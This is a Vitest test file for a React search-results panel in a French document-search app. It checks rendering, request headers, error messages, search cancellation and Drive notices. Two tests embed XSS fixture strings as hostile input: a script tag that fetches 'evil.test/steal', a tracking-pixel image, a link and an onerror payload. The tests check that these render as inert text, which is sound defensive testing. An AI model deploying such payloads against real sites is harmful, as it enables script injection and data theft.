import { render, screen, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { type SearchHit, setCsrfToken } from '../../lib/api'
import { OpenMyDriveProvider } from '../../lib/driveNavigation'
import { DRIVE_NOTICE_MESSAGES, messageFor } from '../../lib/errors'
import { apiError, callsTo, json, mockFetch } from '../../test/fetch'
import { HOSTILE_NAME } from '../../test/fixtures'
import { SearchPanel } from './SearchPanel'

const hit = (rank: number, extra: Partial<SearchHit> = {}): SearchHit => ({
  rank,
  score: 0.8231,
  chunk_id: `chunk-${rank}`,
  document_id: `doc-${rank}`,
  document_name: 'Contrat-A.pdf',
  knowledge_base_id: 'kb-contrats',
  address: {
    location_kind: 'page',
    page_start: 4,
    page_end: 4,
    heading_path: ['Article 9', 'Résiliation'],
  },
  text: 'Le contrat peut être résilié avec un préavis de trois mois.',
  embedding_model: 'bge-m3@5617a9f',
  drive_path: null,
  ...extra,
})

const SEARCH = 'POST /api/knowledge-bases/search'

function renderPanel(knowledgeBaseIds: string[] = ['kb-contrats']) {
  return render(<SearchPanel orgId="org-acme" knowledgeBaseIds={knowledgeBaseIds} />)
}

async function search(query: string) {
  await userEvent.type(screen.getByLabelText('Rechercher dans les documents'), query)
  await userEvent.click(screen.getByRole('button', { name: 'Rechercher' }))
}

const results = () => screen.getByRole('list', { name: 'Résultats de la recherche' })
const summary = () => screen.getByRole('status', { name: 'Recherche' })

beforeEach(() => setCsrfToken('csrf-carole'))
afterEach(() => {
  setCsrfToken(null)
  vi.restoreAllMocks()
})

describe('SearchPanel', () => {
  it('rang, proximité de sens, document, adresse, texte', async () => {
    const spy = mockFetch({
      [SEARCH]: json({
        drive_notice: null,
        hits: [
          hit(1),
          hit(2, {
            score: 0.61,
            document_name: 'Avenant.docx',
            address: { location_kind: 'none', page_start: null, page_end: null, heading_path: [] },
            text: 'Avenant n° 2.',
          }),
          hit(3, {
            score: 0.5,
            document_name: 'Tarifs.xlsx',
            address: { location_kind: 'sheet', page_start: 2, page_end: 2, heading_path: [] },
            text: 'Tarif horaire : 90 €',
          }),
        ],
      }),
    })
    renderPanel()

    await search('  résiliation du contrat ')

    const items = within(await screen.findByRole('list', { name: 'Résultats de la recherche' }))
      .getAllByRole('listitem')
    expect(items).toHaveLength(3)
    // In the order of the server (rank), each with its document, address, score and text.
    expect(items[0]).toHaveTextContent('Résultat 1')
    expect(within(items[0]).getByText('Contrat-A.pdf')).toBeInTheDocument()
    expect(within(items[0]).getByText('Article 9 › Résiliation › page 4')).toBeInTheDocument()
    expect(within(items[0]).getByText('Proximité de sens : 0,82')).toBeInTheDocument()
    expect(
      within(items[0]).getByText('Le contrat peut être résilié avec un préavis de trois mois.'),
    ).toBeInTheDocument()
    expect(items[1]).toHaveTextContent('Résultat 2')
    expect(within(items[1]).getByText('Avenant.docx')).toBeInTheDocument()
    expect(within(items[1]).getByText('Proximité de sens : 0,61')).toBeInTheDocument()
    expect(items[1]).not.toHaveTextContent('›')
    expect(items[2]).toHaveTextContent('Résultat 3')
    expect(within(items[2]).getByText('feuille 2')).toBeInTheDocument()
    expect(within(items[2]).getByText('Proximité de sens : 0,50')).toBeInTheDocument()
    expect(summary()).toHaveTextContent('3 passages trouvés.')
    expect(summary()).toHaveAttribute('aria-live', 'polite')

    // A POST: the query never goes in a URL.
    const [call] = callsTo(spy, SEARCH)
    expect(call.body).toEqual({
      query: 'résiliation du contrat',
      knowledge_base_ids: ['kb-contrats'],
    })
    expect([...call.query.keys()]).toEqual([])
    expect(call.headers.get('X-CSRF-Token')).toBe('csrf-carole')
    expect(call.headers.get('X-Organization-Id')).toBe('org-acme')
  })

  it('proximité de sens, aucun libellé de tri par score, texte brut', async () => {
    // Spec 007, AC-11 (QP2): the order is the fusion's, so scores need not decrease.
    const script = '<script>fetch("https://evil.test/steal")</script>'
    const image = '![x](https://evil.test/pixel.png)'
    const spy = mockFetch({
      [SEARCH]: json({
        drive_notice: null,
        hits: [
          hit(1, { score: 0.61, document_name: `${script}.pdf`, text: `ART-2041 ${image}` }),
          hit(2, { score: 0.87, document_name: 'Avenant.docx' }),
        ],
      }),
    })
    const { container } = renderPanel()

    await search('ART-2041')

    const items = within(await screen.findByRole('list', { name: 'Résultats de la recherche' }))
      .getAllByRole('listitem')
    expect(within(items[0]).getByText('Proximité de sens : 0,61')).toBeInTheDocument()
    expect(within(items[1]).getByText('Proximité de sens : 0,87')).toBeInTheDocument()
    expect(document.body.textContent).not.toMatch(/score|tri(é|ée|és|ées)? par/i)
    expect(within(items[0]).getByText(`${script}.pdf`)).toBeInTheDocument()
    expect(within(items[0]).getByText(`ART-2041 ${image}`)).toBeInTheDocument()
    expect(container.querySelector('img, a, script, iframe, object, embed')).toBeNull()
    expect(spy).toHaveBeenCalledTimes(1)
  })

  it('les lignes d’une feuille se lisent en tableau, sans ses barres', async () => {
    mockFetch({
      [SEARCH]: json({
        drive_notice: null,
        hits: [hit(1, { text: '| Client | Montant |\n| --- | --- |\n| Awa | <b>12 500</b> |' })],
      }),
    })
    renderPanel()

    await search('Awa')

    const sheet = within(await screen.findByRole('table'))
    expect(sheet.getByRole('columnheader', { name: 'Montant' })).toBeInTheDocument()
    expect(sheet.getByRole('cell', { name: '<b>12 500</b>' })).toBeInTheDocument()
    expect(document.body.textContent).not.toContain('---')
  })

  it('contenu piégé affiché en texte brut, aucune requête', async () => {
    // AC-75: a script tag and a remote Markdown image in the passage, the document name and a
    // heading; the guard of `src/test/setup.ts` fails the test on any other request.
    const script = '<script>fetch("https://evil.test/steal")</script>'
    const image = '![x](https://evil.test/pixel.png)'
    const link = '<a href="https://evil.test">clic</a>'
    const spy = mockFetch({
      [SEARCH]: json({
        drive_notice: null,
        hits: [
          hit(1, {
            document_name: `${script}.md`,
            address: {
              location_kind: 'none',
              page_start: null,
              page_end: null,
              heading_path: [image, '<img src=x onerror=alert(1)>'],
            },
            text: `${script} ${image} ${link}`,
          }),
        ],
      }),
    })
    const { container } = renderPanel()

    await search('rapport')

    expect(await screen.findByText(`${script}.md`)).toBeInTheDocument()
    expect(screen.getByText(`${image} › <img src=x onerror=alert(1)>`)).toBeInTheDocument()
    expect(screen.getByText(`${script} ${image} ${link}`)).toBeInTheDocument()
    expect(container.querySelector('img, a, script, iframe, object, embed')).toBeNull()
    expect(container.innerHTML).not.toContain('<script')
    expect(spy).toHaveBeenCalledTimes(1)
  })

  it("modèle d'embeddings indisponible : message", async () => {
    mockFetch({ [SEARCH]: apiError(503, 'embedding_model_unavailable') })
    renderPanel()

    await search('résiliation')

    expect(await screen.findByRole('alert')).toHaveTextContent(
      'La recherche dans les documents est momentanément indisponible. Réessayez dans quelques minutes.',
    )
    expect(screen.queryByText('Raw server message.')).not.toBeInTheDocument()
    expect(screen.queryByRole('list', { name: 'Résultats de la recherche' })).not.toBeInTheDocument()
  })

  it.each([
    ['not_a_knowledge_base_member', 403],
    ['knowledge_base_not_found', 404],
  ])('recherche refusée : message propre au code [%s]', async (code, status) => {
    mockFetch({ [SEARCH]: apiError(status, code) })
    renderPanel()

    await search('résiliation')

    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor(code))
    expect(screen.queryByText('Raw server message.')).not.toBeInTheDocument()
  })

  it('aucun résultat', async () => {
    mockFetch({ [SEARCH]: json({ drive_notice: null, hits: [] }) })
    renderPanel()

    await search('licorne')

    await vi.waitFor(() =>
      expect(summary()).toHaveTextContent('Aucun passage ne correspond à votre recherche.'),
    )
    expect(screen.queryByRole('list', { name: 'Résultats de la recherche' })).not.toBeInTheDocument()
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
  })

  it('recherche vide : rien envoyé', async () => {
    const spy = mockFetch({})
    renderPanel()

    await userEvent.type(screen.getByLabelText('Rechercher dans les documents'), '   ')
    await userEvent.click(screen.getByRole('button', { name: 'Rechercher' }))

    expect(screen.getByRole('alert')).toHaveTextContent('Saisissez votre recherche.')
    expect(spy).not.toHaveBeenCalled()
  })

  it('nouvelle recherche : la précédente est abandonnée, résultats remplacés', async () => {
    let first: AbortSignal | undefined
    const spy = mockFetch({
      [SEARCH]: [
        (call) => {
          first = call.signal
          return new Promise<Response>(() => {})
        },
        json({ drive_notice: null, hits: [hit(1, { document_name: 'Second.pdf' })] }),
      ],
    })
    renderPanel(['kb-contrats', 'kb-rh'])

    await search('premier')
    expect(summary()).toHaveTextContent('Recherche en cours…')
    await userEvent.clear(screen.getByLabelText('Rechercher dans les documents'))
    await search('second')

    expect(await within(results()).findByText('Second.pdf')).toBeInTheDocument()
    expect(first?.aborted).toBe(true)
    expect(callsTo(spy, SEARCH)[1].body).toEqual({
      query: 'second',
      knowledge_base_ids: ['kb-contrats', 'kb-rh'],
    })
  })

  it.each([
    ['drive_not_connected', true],
    ['drive_reconnect_required', true],
    ['drive_unreachable', false],
    ['drive_unavailable', false],
  ] as const)('avertissement Drive (FR-43) [%s]', async (notice, opens) => {
    const openMyDrive = vi.fn()
    mockFetch({
      [SEARCH]: [
        json({ hits: [hit(1)], drive_notice: notice }),
        json({ hits: [], drive_notice: null }),
      ],
    })
    render(
      <OpenMyDriveProvider value={openMyDrive}>
        <SearchPanel orgId="org-acme" knowledgeBaseIds={['kb-contrats']} />
      </OpenMyDriveProvider>,
    )
    await search('préavis')

    expect(await screen.findByText(DRIVE_NOTICE_MESSAGES[notice])).toHaveAttribute('role', 'status')
    expect(summary()).toHaveTextContent('1 passage trouvé.')
    const button = screen.queryByRole('button', { name: 'Ouvrir Mon Drive' })
    expect(button !== null).toBe(opens)
    if (button !== null) await userEvent.click(button)
    expect(openMyDrive).toHaveBeenCalledTimes(opens ? 1 : 0)

    // Without a notice, nothing is said of Drive, whatever was left out (FR-42).
    await search(' encore')
    await vi.waitFor(() =>
      expect(summary()).toHaveTextContent('Aucun passage ne correspond à votre recherche.'),
    )
    expect(document.body.textContent).not.toMatch(/drive|exclu/i)
  })

  it('chemin Drive en texte brut, aucune requête', async () => {
    const spy = mockFetch({
      [SEARCH]: json({
        hits: [hit(1, { drive_path: ['Contrats partagés', HOSTILE_NAME] })],
        drive_notice: null,
      }),
    })
    const { container } = renderPanel()
    await search('préavis')

    await screen.findByRole('list', { name: 'Résultats de la recherche' })
    expect(
      screen.getByText(`Contrats partagés › ${HOSTILE_NAME} · Article 9 › Résiliation › page 4`),
    ).toBeInTheDocument()
    expect(container.querySelector('script, img, a')).toBeNull()
    expect(spy).toHaveBeenCalledOnce()
  })
})
